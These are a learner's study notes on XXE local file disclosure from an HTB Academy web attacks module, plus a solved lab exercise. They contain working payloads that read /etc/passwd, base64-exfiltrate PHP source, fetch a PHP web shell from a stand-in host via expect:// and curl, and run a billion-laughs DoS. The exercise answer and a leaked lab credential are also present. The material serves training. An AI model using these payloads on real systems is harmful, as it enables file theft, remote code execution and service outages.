# Local File Disclosure (XXE)

> **Module:** Web Attacks (HTB Academy, CPTS path)
> **Section:** Local File Disclosure
> **Status:** Read ✅ | Labs / practice: ⬜

---

## 1. Core Concept

- If a web app parses **unfiltered XML** from user input and we can:
  1. Reference an **external DTD** / define a **custom entity**, and
  2. See that entity's value **reflected** back in the response
- ...then we should be able to define an **external entity pointing to a local file**, and its content will be **disclosed** in the response.

---

## 2. Identifying the Vulnerability

### Step 1 — Find XML-accepting input
- Target: a **Contact Form** (name, tel, email, message).
- Intercepting the submission in Burp shows the data is sent as **XML** to `/submitDetails.php` — a candidate for XXE testing.

### Step 2 — Find a reflected element
- Send the form unmodified → response includes:

```
Check your email email@xxe.htbl for further instructions.
```

- The **email** element's value is **reflected** in the response → this is our **injection + output point**.
- (If nothing is reflected, different "blind" techniques are needed — covered in later sections.)

### Step 3 — Test for entity substitution

Add a DTD with a custom internal entity (insert right after the XML declaration):

```xml
<!DOCTYPE email [
  <!ENTITY company "Inlane Freight">
]>
```

> Note: if a `DOCTYPE` is already declared in the request, just add the `ENTITY` line inside it rather than creating a new DOCTYPE.

- Replace the email field's value with `&company;`.
- **Result:** response shows `Inlane Freight` instead of the literal string `&company;`.
- **Confirmed XXE** — a non-vulnerable app would show `&company;` as raw text, not resolve it.

> **Tip:** If the app normally sends **JSON**, try changing `Content-Type` to `application/xml` and converting the JSON body to XML (online tool) — some apps will still accept and parse XML even if JSON is the default, exposing an unintended XXE path.

---

## 3. Reading Sensitive Files

- Same idea as above, but use `SYSTEM` to point the entity at a **local file**:

```xml
<!DOCTYPE email [
  <!ENTITY company SYSTEM "file:///etc/passwd">
]>
```

- Send → response reflects the **contents of `/etc/passwd`**.
- **Confirmed: local file disclosure via XXE.**
- Real-world targets: **config files** (passwords), SSH keys (**`id_rsa`**) → potential server access.
- Cross-reference: **File Inclusion / Directory Traversal module** for what to do once you have local file read.

> **Tip (Java apps):** Pointing the entity at a **directory** instead of a file can return a **directory listing** — useful for locating interesting files.

---

## 4. Reading Source Code

- Useful for a **Whitebox Penetration Test** — reveals more vulnerabilities, DB passwords, API keys in config/source.
- **Naive attempt:** reference `index.php` directly with `file://` → **fails, empty output**.
  - **Why:** Source files often contain XML special characters (`< > &`) which **break the XML structure** when inlined as an entity value. Binary data would fail for the same reason.

### 4.1 The Fix — PHP Wrapper Filters (PHP-specific)

```xml
<!DOCTYPE email [
  <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
```

- `php://filter/convert.base64-encode/resource=<file>` → **base64-encodes** the file content before it's injected, so it **can't break XML syntax**.
- Response contains a **base64 string** → decode it (e.g. Burp's **Inspector** tab) to get the actual source code.
- **Limitation:** This trick is **PHP-specific**. Other frameworks need a different (more advanced) technique, covered in a later section.

---

## 5. Remote Code Execution (RCE) with XXE

Several possible paths, roughly in order of reliability/ease:

1. **Look for SSH keys** via local file disclosure (above) → direct server access if found.
2. **Hash-stealing trick** (Windows-based apps) — make the server call back to your machine (captures NTLM hash).
3. **`php://expect` filter** (PHP only):
   - Requires the **PHP `expect` module** to be installed/enabled (not default on modern PHP).
   - If the XXE **directly reflects output**, you can run simple commands: `expect://id` and see the result printed.
   - **Breaks down** for output-less contexts or complex commands (e.g. reverse shells) because the command syntax can conflict with XML syntax.

### 5.1 Most Reliable RCE Method — Fetch a Web Shell

**Step 1 — Prepare a PHP web shell and serve it:**

```bash
echo '<?php system($_REQUEST["cmd"]);?>' > shell.php
sudo python3 -m http.server 80
```

**Step 2 — Use XXE + `expect://` to curl the shell onto the target:**

```xml
<?xml version="1.0"?>
<!DOCTYPE email [
  <!ENTITY company SYSTEM "expect://curl$IFS-O$IFS'OUR_IP/shell.php'">
]>
<root>
<name></name>
<tel></tel>
<email>&company;</email>
<message></message>
</root>
```

- **Syntax gotchas:**
  - Replace **all spaces** with `$IFS` (bash's Internal Field Separator) to avoid breaking XML syntax with literal spaces.
  - Avoid characters like `|`, `>`, `{` — they can break the XML structure too.
- On success: you receive an incoming request for `shell.php` on your listener → web shell is now on the target → interact with it for **full command execution**.

> **Caveat:** `expect` module is rarely enabled on modern PHP by default — this is why **XXE is more commonly used for file/source disclosure** (which may reveal other vulns or routes to RCE) rather than direct RCE.

---

## 6. Other XXE-Enabled Attacks

### 6.1 SSRF via XXE
- Can be used to **enumerate open local ports** and access internal/restricted pages through the vulnerable XML parser.
- Full SSRF technique details → **Server-Side Attacks module**; the same approaches apply here.

### 6.2 Denial of Service (Billion Laughs style attack)

```xml
<?xml version="1.0"?>
<!DOCTYPE email [
  <!ENTITY a0 "DOS" >
  <!ENTITY a1 "&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;">
  <!ENTITY a2 "&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;">
  <!ENTITY a3 "&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;">
  <!ENTITY a4 "&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;">
  <!ENTITY a5 "&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;">
  <!ENTITY a6 "&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;">
  <!ENTITY a7 "&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;">
  <!ENTITY a8 "&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;">
  <!ENTITY a9 "&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;">        
  <!ENTITY a10 "&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;">        
]>
<root>
<name></name>
<tel></tel>
<email>&a10;</email>
<message></message>
</root>
```

- Each entity references the previous one **10 times**, exponentially expanding (`a10` expands to 10^10 copies of `"DOS"`) → exhausts server memory.
- **Modern servers (e.g. Apache) typically protect against entity self-reference/exponential expansion**, so this **may not work** against current infrastructure — but worth testing per-target.

---

## 7. Key Takeaways

- **Reflected output is the easiest signal** for XXE — find where your XML field's value shows up in the response, then test entity substitution there.
- `file://` works for **text/XML-safe content**; anything with special chars or binary data needs **`php://filter/convert.base64-encode`** (PHP-only) to avoid breaking the XML.
- **RCE via XXE is opportunistic**, not guaranteed — SSH key disclosure or writing a web shell via `expect://` are the most reliable paths; `expect` itself is rarely enabled by default.
- XXE isn't just "read a file" — it can pivot into **SSRF** (internal network access) and **DoS** (entity expansion), though modern parsers often mitigate the DoS variant.
- **Priority in real engagements:** file/source disclosure first (often enough on its own, and can reveal further vulns/credentials) — RCE is a bonus when conditions allow.

---

## 8. Methodology Checklist (reusable)

1. Find a form/endpoint sending data as **XML** (or coercible to XML via `Content-Type` change).
2. Identify which submitted field's value is **reflected** in the response.
3. Add/extend a `DOCTYPE` with a test internal `ENTITY` → confirm substitution works.
4. Switch to `SYSTEM "file:///path"` → attempt to read **`/etc/passwd`** or other known files.
5. For source code: try `php://filter/convert.base64-encode/resource=<file>` (PHP targets) → decode the result.
6. If output is reflected: try `php://expect` for direct command execution (if feasible).
7. For full RCE: host a **web shell**, use `expect://curl ... -O ...` (spaces → `$IFS`) to pull it onto the target, then interact with it.
8. Consider **SSRF** (internal port/service enumeration) and **DoS** (entity expansion) as additional impact angles, time permitting.

---

## 9. Things to Revisit / Work On

- [ ] Practice this exact chain on the HTB Contact Form exercise: reflect → internal entity → `file:///etc/passwd` → source code via PHP filter
- [ ] Practice the `expect://` web shell delivery chain (set up local HTTP server + listener)
- [ ] Review `$IFS` and other bash tricks for building commands without spaces/forbidden characters
- [ ] Cross-reference the **File Inclusion / Directory Traversal module** for local file disclosure follow-up techniques
- [ ] Cross-reference the **Server-Side Attacks module** for full SSRF methodology
- [ ] Try the DoS payload against the exercise and note whether it's mitigated
- [ ] Next section: likely a framework-agnostic method for reading source code
- [ ] Skills assessment for XXE

---

## 10. My Notes

<!-- Add your own payloads, Burp screenshots notes, and lab findings below -->

Question 1
Try to read the content of the 'connection.php' file, and submit the value of the 'api_key' as the answer.

### so i capture the request of the vulnerable XXE and sent to repeater and modify it too:

POST /submitDetails.php HTTP/1.1
Host: 10.129.234.170
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: text/plain;charset=UTF-8
Content-Length: 252
Origin: http://10.129.234.170
Connection: keep-alive
Referer: http://10.129.234.170/
Priority: u=0

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=connection.php">
]>
<root>
<name>jhbn </name>
<tel>hbjkjn</tel>
<email>&company;</email>
<message>jnjnj</message>
</root>

### Request Response

HTTP/1.1 200 OK
Date: Tue, 24 Nov 2026 22:07:59 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Length: 344
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

Check your email PD9waHAKCiRhcGlfa2V5ID0gIlVUTTFOak0wTW1SekoyZG1jVEl6TkQwd01YSm5aWGRtYzJSbUNnIjsKCnRyeSB7CgkkY29ubiA9IHBnX2Nvbm5lY3QoImhvc3Q9bG9jYWxob3N0IHBvcnQ9NTQzMiBkYm5hbWU9dXNlcnMgdXNlcj1wb3N0Z3JlcyBwYXNzd29yZD1pVWVyXnZkKGUxUGw5Iik7Cn0KCmNhdGNoICggZXhjZXB0aW9uICRlICkgewogCWVjaG8gJGUtPmdldE1lc3NhZ2UoKTsKfQoKPz4K for further instructions.

### Then i highted the base64 encode in the burp, then i got the encoded one at the right side of the tab

Answer : UTM1NjM0MmRzJ2dmcTIzND0wMXJnZXdmc2RmCg